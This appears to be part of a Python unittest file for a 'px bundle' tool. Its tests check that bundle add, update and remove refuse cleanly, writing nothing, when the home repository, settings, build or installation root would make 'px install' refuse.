        self.overlay("n-step"); lay = self.home / "skills/beta/data/layout.json"; keep = lay.read_bytes(); lay.unlink(); self.commit_home("layout.json gone for now")
        self.assertIsInstance(self.run_install(check_only=True)[0], T.install.InstallError)
        before = self.snap(); rc, out = self.run_px("bundle", "add", str(self.put("n-kit", skills=("n-step",))), "--yes", "--by", "t", "--no-install")
        self.refused(before, rc, out, "report-labels", "layout.json", "(already there)", "correct the home first")
        lay.write_bytes(keep); self.commit_home("layout.json back")
        rc, iout = self.run_install(check_only=True); self.assertEqual(rc, 0, iout)


class P2d_FaultsInTheBuild(WholeRule):
    def test_d_the_contract_check_cut_in_both_builds(self):
        """F2 and rule 4: the home's contract check answers cut short in both builds (a composition problem n-kit
        would bring is behind it): add stops as not known, nothing written."""
        self.overlay("n-step"); before = self.snap()
        rc, out = self.drive(["add", str(self.put("n-kit", skills=("n-step",))), "--yes", "--by", "t", "--no-install"],
                             CUT_RUN.format(tool="check.py", where=["/would-be/homeproc", "/as-it-is/homeproc"], extra="'check_bundle' not in s"))
        self.refused(before, rc, out, "not known")
        rc, iout = self.run_install(check_only=True); self.assertEqual(rc, 0, iout)

    def test_e_the_bundle_check_cut_in_both_builds_on_update(self):
        """Rule 4: the installer's bundle check of k-kit answers cut short in both builds: update stops as not known."""
        self.added("k-kit"); before = self.snap()
        rc, out = self.drive(["update", "k-kit", str(self.put("k-kit", extra="0.2.0")), "--yes", "--by", "t", "--no-install"],
                             CUT_RUN.format(tool="check_bundle.py", where=["/would-be/", "/as-it-is/"], extra="True"))
        self.refused(before, rc, out, "not known")


class NoRoot(WholeRule):
    def test_a_home_with_no_install_root_stops_every_verb(self):
        """Rule 4: a home the installer cannot build (praxis.yaml without install: root:) stops add, update and remove as
        not known, nothing written."""
        self.added("k-kit")
        (self.home / "praxis.yaml").write_text(f"install:\n  source: {self.src}\n  required:\n    beta: [data/layout.json]\n"); self.commit_home("no root")
        for argv in (("add", str(self.put("v-kit"))), ("update", "k-kit", str(self.put("k-kit", extra="0.2.0"))), ("remove", "k-kit")):
            with self.subTest(argv[0]):
                before = self.snap(); rc, out = self.run_px("bundle", *argv, "--yes", "--by", "t", "--no-install")
                self.refused(before, rc, out, "not known", "install: root")


class Asked(WholeRule):
    def test_the_home_moves_after_the_first_write(self):
        """Rule 3 after the first write: a home commit made between the note and the commit stops the run before its
        commit, as a stopped run; the next run validates the home as it is then and finishes it."""
        patch = ("_w = bundle.write_record\n"
                 "def write_record(home, raw, entries):\n"
                 "    (home / 'notes.md').write_text('a note\\n'); subprocess.run(['git', '-C', str(home), 'add', '--', 'notes.md'], check=True)\n"
                 "    subprocess.run(['git', '-C', str(home), 'commit', '-qm', 'a note', '--', 'notes.md'], check=True)\n"
                 "    return _w(home, raw, entries)\n"
                 "bundle.write_record = write_record\n")
        b = self.put("k-kit"); rc, out = self.drive(["add", str(b), "--yes", "--by", "t", "--no-install"], patch)
        self.assertNotEqual(rc, 0, out); self.assertIn("changed while px bundle was asking", out); self.assertNotIn("Traceback", out)
        self.assertNotIn("k-kit", self.g(self.home, "show", "HEAD:bundles.yaml") if self.g(self.home, "ls-tree", "HEAD", "bundles.yaml") else "")
        rc, out = self.run_px("bundle", "add", str(b), "--yes", "--by", "t", "--no-install")
        self.assertEqual(rc, 0, out); self.assertIn("stopped", out); self.assertEqual(self.status(), "", out)
        self.assertIn("k-kit:", self.g(self.home, "show", "HEAD:bundles.yaml"))

    def test_a_stopped_run_is_committed_only_when_the_installer_takes_it(self):
        """A run stopped before its commit; the home then maps {ref:kit-rules} to its own file (committed by itself).
        The next run on that name finds the stopped run's change would make a home px install refuses: it refuses, names
        it, and commits nothing."""
        r = self.put("r-kit", refs=("kit-rules",))
        rc, out = self.run_px("bundle", "add", str(r), "--yes", "--by", "t", "--no-install", kill="commit")
        self.assertEqual(rc, -signal.SIGKILL, out); self.assertTrue((self.home / "bundles/r-kit").is_dir())
        (self.home / "references").mkdir(); (self.home / "references/kit-rules.md").write_text("# The home's own rules\n")
        p = self.home / "praxis.yaml"; p.write_text(p.read_text() + f"handles:\n  ref:\n    kit-rules: {self.home}/references/kit-rules.md\n")
        T.git(self.home, "add", "--", "praxis.yaml", "references"); T.git(self.home, "commit", "-qm", "the home maps kit-rules", "--", "praxis.yaml", "references")
        before = self.snap(); rc, out = self.run_px("bundle", "add", str(r), "--yes", "--by", "t", "--no-install")
        self.refused(before, rc, out, "{ref:kit-rules} is both")
        rc, iout = self.run_install(check_only=True); self.assertEqual(rc, 0, iout)   # HEAD, without the stopped run's change


class SaidPlainly(WholeRule):
    def test_help_prints_the_two_trust_sentences(self):
        rc, out = self.run_px("bundle", "--help"); self.assertEqual(rc, 0, out)
        self.assertIn("A bundle is added from a folder you wrote or trust. The check finds mistakes; it does not make a stranger's bundle safe.", " ".join(out.split()))

    def test_add_says_which_home_skill_folder_it_composes_into_the_bundles_skill(self):
        self.overlay("k-step"); (self.home / "skills/k-step/placement.yaml").unlink(); self.commit_home("an overlay without slots")
        rc, out = self.run_px("bundle", "add", str(self.put("k-kit", skills=("k-step",))), "--yes", "--by", "t", "--no-install"); self.assertEqual(rc, 0, out)
        self.assertIn("skills/k-step will be composed into the bundle's skill k-step", out)


class InstallerRefusals(WholeRule):
    """Rule 2, swept by site: each refusal px install --check or px install makes before its switch (adapters/install.py,
    REFUSALS.md), set up in the home, the source or the installation root so that px install refuses at that site; then
    px bundle add of a bundle that is fine on its own must refuse too, with nothing written, never exit 0."""

    def cases(self):
        H, S = self.home, self.src
        def settings(text): (H / "praxis.yaml").write_text(text); self.commit_home("settings")
        base = f"install:\n  root: {self.root}\n  source: {S}\n"
        req = "  required:\n    beta: [data/layout.json]\n"
        def link_in(repo, rel):
            (repo / rel).symlink_to("/etc/hosts"); T.git(repo, "add", "-A"); T.git(repo, "commit", "-qm", "a link")
        def home_skill(n, text):
            (H / "skills" / n).mkdir(); (H / "skills" / n / "SKILL.md").write_text(T.SKILL.format(name=n).replace("scope: public", "scope: private").replace("Test.", "Test. " + text))
            self.commit_home(f"skill {n}")
        def hand_bundle_file():
            self.added("h-kit"); (H / "bundles/h-kit/.postinstall").write_text("echo hi\n"); self.commit_home("a file by hand in h-kit")
        def git_address():
            self.added("g-kit"); rec = H / "bundles.yaml"; t = rec.read_text(); old = next(l for l in t.splitlines() if l.startswith("    source: "))
            rec.write_text(t.replace(old, '    source: "git+file:///nowhere/r@' + HEX + '"')); self.commit_home("a git address by hand")
        def slot():
            f = H / "skills/alpha/placement.yaml"; f.write_text(f.read_text() + '  nosuch-slot: ["Accounts"]\n'); self.commit_home("a slot alpha does not mark")
        def own_door(where, n):
            d = where / ".claude/skills" / n; d.mkdir(parents=True); (d / "SKILL.md").write_text(f"---\nname: {n}\n---\nMine.\n")
        def installed_then(f):
            rc, out = self.run_install(); self.assertEqual(rc, 0, out); f()
        def manifest():
            m = self.root / "current/MANIFEST.json"; os.chmod(m, 0o644); m.write_text("not a manifest\n")
        def current_file(): self.root.mkdir(); (self.root / "current").write_text("x\n")
        def last_switch(): self.root.mkdir(); (self.root / "last-switch.json").write_text("not a record\n")
        return [  # (site, setup, px install --check (True) or px install (False), words of its refusal)
            ("inputs: the home is not a git checkout", lambda: (H / ".git").rename(H / ".git-aside"), True, "is not a git checkout"),
            ("settings: no install: root:", lambda: settings(f"install:\n  source: {S}\n" + req), True, "no install: root:"),
            ("settings: install: not a mapping", lambda: settings("install: here\n"), True, "must be a mapping"),
            ("settings: install: required: not lists", lambda: settings(base + "  required:\n    beta: data/layout.json\n"), True, "install: required: must map"),
            ("the source is not a git checkout", lambda: ((self.out / "nosrc").mkdir(), settings(f"install:\n  root: {self.root}\n  source: {self.out / 'nosrc'}\n" + req)), True, "is not a git checkout"),
            ("the branch names no commit", lambda: settings(base + "  branch: nosuch\n" + req), True, "does not name one commit"),
            ("export: a link in the code commit", lambda: link_in(S, "core/hosts.md"), True, "holds a link or a submodule"),
            ("export: a link in the home commit", lambda: link_in(H, "skills/alpha/hosts.md"), True, "holds a link or a submodule"),
            ("build: the skill map", lambda: self.write_settings("skill_names:\n  gamma: nothere\n"), True, "nothere"),
            ("build: a required file missing", lambda: ((H / "skills/beta/data/layout.json").unlink(), self.commit_home("no layout")), True, "required private file missing"),
            ("build: required names a skill with no folder", lambda: settings(base + req + "    nosuch: [x.md]\n"), True, "which has no folder"),
            ("build: the home commit's contract check", lambda: home_skill("mine", "Ask Claude Opus at 09:00 every day, then read $HOME/notes."), True, "contract check of the home commit"),
            ("build: a listed bundle's check", hand_bundle_file, True, "bundle h-kit"),
            ("build: a git address in the record", git_address, True, "not available yet"),
            ("build: a {ref:} the installation lacks", lambda: home_skill("cite", "Read {ref:nosuch}."), True, "{ref:nosuch}"),
            ("build: handles.ref outside the installation", lambda: self.write_settings("handles:\n  ref:\n    kit: /nowhere/kit.md\n"), True, "outside this installation"),
            ("build: the composition", slot, True, "nosuch-slot"),
            ("doorways: a user-level folder of his own", lambda: own_door(self.user, "alpha"), True, "is not Praxis's"),
            ("doorways: a home-level folder of his own", lambda: own_door(H, "beta"), True, "is not Praxis's"),
            ("the current installation's manifest", lambda: installed_then(manifest), True, "manifest"),
            ("the installation root: current is not a link", current_file, True, "current"),
            ("the installation root: the record of the last switch", last_switch, False, "is not a record of a switch"),
            ("this machine's settings: engine.json", lambda: (H / "engine.json").mkdir(), True, "engine.json"),
        ]

    def test_every_refusal_site_before_the_switch(self):
        home0, src0 = self.head(), self.g(self.src, "rev-parse", "HEAD")
        def undo():
            if (self.home / ".git-aside").is_dir(): (self.home / ".git-aside").rename(self.home / ".git")
            for repo, at in ((self.home, home0), (self.src, src0)): T.git(repo, "reset", "-q", "--hard", at); T.git(repo, "clean", "-fdq")
            for p in (self.root, self.user / ".claude", self.home / ".claude", self.home / "engine.json", self.out / "nosrc"):
                if p.is_dir() and not p.is_symlink(): shutil.rmtree(p)
                elif p.exists() or p.is_symlink(): p.unlink()
        bad, by = [], {"the would-be build": 0, "an earlier check": 0}
        cases = self.cases()
        for site, setup, check_only, words in cases:
            setup()
            irc, iout = self.run_install(check_only=check_only)
            if not isinstance(irc, T.install.InstallError) or words not in str(irc): bad.append((site, "px install did not refuse it here", str(irc)[-300:], iout[-200:]))
            before = self.snap()
            try: rc, out = self.run_px("bundle", "add", str(self.put("k-kit")), "--yes", "--by", "t", "--no-install")
            except AssertionError as e: rc, out = 0, f"the invariant: {e}"
            if rc == 0 or rc == "hung" or "Traceback" in out or self.snap() != before or os.listdir(self.tmpdir): bad.append((site, "add", rc, out[-400:]))
            else: by["the would-be build" if ("px install would refuse it" in out or "whether px install would take" in out) else "an earlier check"] += 1
            undo()
        total("installer refusal sites", {"sites": len(cases), **{f"refused by {k}": v for k, v in by.items()}}, len(cases), bad)
        self.assertEqual(bad, [])


if __name__ == "__main__":
    unittest.main()
